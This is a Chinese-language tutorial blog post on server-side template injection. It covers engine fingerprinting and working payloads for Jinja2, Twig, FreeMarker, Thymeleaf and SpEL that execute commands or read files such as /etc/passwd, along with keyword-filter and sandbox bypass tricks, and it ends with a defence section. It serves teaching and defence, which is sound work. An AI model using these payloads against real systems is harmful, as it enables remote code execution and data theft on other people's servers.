---
date: 2026-11-30
draft: false
title: '模板注入（SSTI）：从 {{7*7}} 到命令执行'
tags: [SSTI, Web安全, Jinja2, Twig, FreeMarker]
categories: [网络安全]
---

# 模板注入（SSTI）：从 `{{7*7}}` 到命令执行

> 模板注入的核心只有一句话：用户输入被当成了模板源码，而不是模板变量。剩下的事情，是判断这是哪个引擎，以及这个引擎能把攻击者带到多远。

---

## 模板引擎在做什么

Web 模板引擎负责把“页面长什么样”和“数据是什么”分开。控制器把数据交给模板，引擎按模板里的占位符替换，生成 HTML 返回给浏览器。Flask 的 Jinja2、PHP 的 Twig、Java 的 FreeMarker 和 Thymeleaf 都是这个思路。

正常流程里，用户输入是数据：

```python
return render_template("hello.html", name=request.args.get("name"))
```

模板中的 `{{ name }}` 会被替换成用户输入，但输入里的 `{{ 7*7 }}` 只会原样显示。

出问题的是另一种写法：

```python
@app.route("/hello")
def hello():
    name = request.args.get("name", "world")
    return render_template_string("<h1>Hello, " + name + "</h1>")
```

这里用户输入被拼进了模板源码。请求 `?name={{7*7}}`，Jinja2 会先编译再渲染，返回 `Hello, 49`。从这一刻起，攻击者写的不是数据，而是模板语法。

SSTI 不限定语言。只要应用把不可信输入当模板内容，Python、PHP、Java、Ruby、Node.js 都可能中招。影响从信息泄露、任意文件读取一直到命令执行，具体能走多远取决于引擎的能力和沙箱配置。

---

## 第一步：判断引擎

不同引擎的语法不一样，先发几个探针看回显。常用的判断载荷如下：

| 载荷 | 可能命中的引擎 | 说明 |
| --- | --- | --- |
| `{{7*7}}` | Jinja2、Twig、Nunjucks | 最常见的一类 |
| `{{7*'7'}}` | Jinja2 / Twig | Jinja2 返回 `7777777`，Twig 返回 `49` |
| `${7*7}` | FreeMarker、Velocity、Mako、Thymeleaf | Java 系和 Python 的 Mako 都常见 |
| `<%= 7*7 %>` | ERB、EJS | Ruby 和 Node.js |
| `#{7*7}` | Ruby 模板 | Slim、Haml 等 |
| `*{7*7}` | Thymeleaf | 选择器语法 |
| `{7*7}` | Smarty | PHP |
| `@(7*7)` | Razor | .NET |

实际测试时不要只发一个。把 `{{7*7}}`、`${7*7}`、`<%= 7*7 %>`、`#{7*7}` 都试一遍，观察哪个被计算成了 `49`。如果返回的还是原字符串，说明输入没有进入模板，或者被转义了。

还有几个辅助判断：

- `{{7*'7'}}` 在 Jinja2 里是字符串重复，结果是 `7777777`；Twig 会把字符串转成数字，结果是 `49`。
- `{{ config }}`、`{{ self }}` 能直接吐出对象信息，基本可以确定是 Flask/Jinja2。
- `${7*7}` 返回 `49` 时，结合响应头、报错页和 URL 后缀判断是 Java 还是 Python。

---

## Jinja2：从对象链到命令执行

Jinja2 是 Flask 默认的模板引擎，也是 CTF 里出现最多的一类。它的表达式可以访问 Python 对象，于是有了经典的“对象链”利用。

先看基础：

```jinja
{{ ''.__class__ }}
{{ ''.__class__.__mro__ }}
{{ ''.__class__.__mro__[1].__subclasses__() }}
```

`''.__class__` 是 `str`，`str.__mro__[1]` 是 `object`，`object.__subclasses__()` 会列出当前解释器里所有已加载的类。列表里通常能找到 `subprocess.Popen`、`_io.FileIO`、`warnings.catch_warnings` 这类可以利用的类，但下标随 Python 版本和加载的模块变化，不能死记。

一个比较通用的文件读取思路是找到 `_io.FileIO` 或类似类：

```jinja
{{ ''.__class__.__mro__[1].__subclasses__()[X]('/etc/passwd').read() }}
```

把 `X` 换成实际下标。先打印整个列表，再用 `grep` 找类名。

Flask 环境里有更省事的全局对象。以下载荷在不少版本里可以直接执行命令：

```jinja
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ lipsum.__globals__['os'].popen('id').read() }}
{{ url_for.__globals__['os'].popen('id').read() }}
{{ get_flashed_messages.__globals__['os'].popen('id').read() }}
{{ config.__class__.__init__.__globals__['os'].popen('id').read() }}
```

`cycler`、`lipsum`、`url_for`、`get_flashed_messages` 都是 Flask 注入到模板上下文里的函数，它们的 `__globals__` 指向所在模块的全局命名空间，里面通常有 `os`。`config` 则是 Flask 的配置对象，沿着类链也能摸到 `os`。

如果目标是读文件而不是执行命令：

```jinja
{{ open('/etc/passwd').read() }}
{{ ''.__class__.__mro__[1].__subclasses__()[X]('/flag').read() }}
```

`open` 不一定在模板全局里，所以更多时候还是走对象链。

---

## 当关键字被过滤

WAF 或沙箱经常拦 `__class__`、`__globals__`、`os`、`system` 这些字符串。绕过方式基本是“换一种写法拿到同一个属性”。

用 `attr` 过滤器：

```jinja
{{ ''|attr('__class__')|attr('__mro__')|attr('__getitem__')(1)|attr('__subclasses__')() }}
```

用字符串拼接：

```jinja
{{ ''['__cla'~'ss__'] }}
{{ ''['__cl'~'ass__'] }}
```

用变量：

```jinja
{% set a = '__class__' %}
{{ ''[a] }}
```

用十六进制转义：

```jinja
{{ ''["\x5f\x5fclass\x5f\x5f"] }}
```

用 `request` 传参，把敏感字符串放在请求里：

```jinja
{{ ''[request.args.get('a')] }}
```

请求 `?a=__class__` 即可。

`{% print(...) %}` 在部分版本里可以替代 `{{ ... }}`：

```jinja
{% print(''.__class__.__mro__[1].__subclasses__()) %}
```

这些手法不保证对每个版本都有效，但思路一样：让模板运行时拼出被过滤的属性名，或者换一个能访问属性的入口。

---

## 沙箱不是保险箱

Jinja2 提供 `SandboxedEnvironment`，会限制访问以下划线开头的属性，也会拦截不安全的调用。很多应用以为开了沙箱就安全了，实际并非如此。

沙箱的检查依赖属性名和调用上下文。历史上出现过多条绕过链，常见入口包括：

- 模板上下文里自带的对象，比如 `cycler`、`lipsum`、`request`、`config`。
- 过滤器、测试函数和全局函数的 `__globals__`。
- `format`、`attr`、`map`、`select` 等内置能力的组合。
- 应用自己注册的过滤器或全局函数，它们可能带着 `os`、`subprocess` 等模块。

沙箱能提高门槛，但不能当成最后一道防线。真正的隔离要靠进程、容器和权限控制。

---

## PHP Twig

Twig 的经典利用链依赖 `_self.env`。老版本可以这样注册并调用回调：

```twig
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

把 `exec` 换成 `system`、`passthru`、`shell_exec` 也可以，具体看哪些函数没被禁用。

Twig 2.x 的一些版本可以用过滤器回调：

```twig
{{['id']|filter('system')}}
{{['id']|map('system')|join}}
```

这类载荷依赖版本和沙箱配置，较新的 Twig 已经收紧了回调限制。实战中先确认 Twig 版本，再逐个尝试。

Symfony 项目里还可以从 `app` 对象摸到请求和服务容器：

```twig
{{ app.request.server.all|join(',') }}
{{ app.request.query.get('name') }}
```

如果应用把用户输入拼进模板名，Twig 还可能出现模板路径穿越，比如用 `../../` 读取其他模板文件。这一类问题常和文件包含一起出现。

---

## Java 系：FreeMarker、Thymeleaf、Velocity

Java 模板引擎的利用更依赖类加载和对象构造。FreeMarker 最经典的载荷是 `Execute`：

```freemarker
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```

`?new()` 会实例化类，`Execute` 的 `exec` 方法直接调用 `Runtime.exec`。如果目标禁用了 `Execute`，可以尝试 `ObjectConstructor`：

```freemarker
<#assign oc="freemarker.template.utility.ObjectConstructor"?new()>
<#assign pb=oc("java.lang.ProcessBuilder","id")>
<#assign p=pb.start()>
```

FreeMarker 从 2.3.17 开始提供 `TemplateClassResolver`，默认策略和配置会影响 `?new()` 能加载哪些类。遇到报错时，先看是不是类解析器拦住了。

Thymeleaf 的 SSTI 常见于 Spring 的视图名注入。控制器如果直接把用户输入当视图名返回，攻击者可以构造：

```text
__${T(java.lang.Runtime).getRuntime().exec("id")}__::.x
```

如果用户输入进入了 `th:text` 之类的表达式，也可以直接写：

```html
<span th:text="${T(java.lang.Runtime).getRuntime().exec('id')}"></span>
```

Spring 的 SpEL 不是模板引擎，但表达式注入的利用方式很接近：

```text
${T(java.lang.Runtime).getRuntime().exec('id')}
```

Velocity 的利用通常从 `$class` 或上下文对象出发，构造 `Runtime` 调用。不同版本和工具类暴露面差别很大，实战里更常见的是先找应用自己塞进上下文的危险对象。

---

## 防御

最有效的做法是不要把用户输入拼进模板源码。需要动态内容时用模板变量：

```python
return render_template("hello.html", name=name)
```

如果业务确实允许用户自定义模板，比如邮件模板、报表模板，至少要做到：

- 使用沙箱环境，并限制可访问的类、方法和全局函数。
- 维护允许列表，只开放必要的变量和过滤器。
- 把模板渲染放在低权限进程或容器里，隔离文件系统、网络和密钥。
- 关闭引擎的危险内置能力。FreeMarker 配置 `TemplateClassResolver`，Twig 开启沙箱，Jinja2 使用 `SandboxedEnvironment` 并审查自定义过滤器。
- 及时升级模板引擎。很多利用链依赖已知漏洞。
- 不要把 WAF 当唯一防线。编码、拼接、大小写和注释都能绕过关键字检测。

SSTI 的破坏力通常被低估。一个看似只负责展示的模板，只要能把对象链走到 `os` 或 `Runtime`，就可以直接拿到 shell。排查时不要只验证 `{{7*7}}`，要确认渲染上下文里有哪些对象、哪些函数，以及沙箱到底拦了什么。

---

## 参考

- PortSwigger Web Security Academy: Server-side template injection
- Jinja2 官方文档：Sandbox
- Twig 官方文档：Sandbox Extension
- FreeMarker 官方文档：TemplateClassResolver
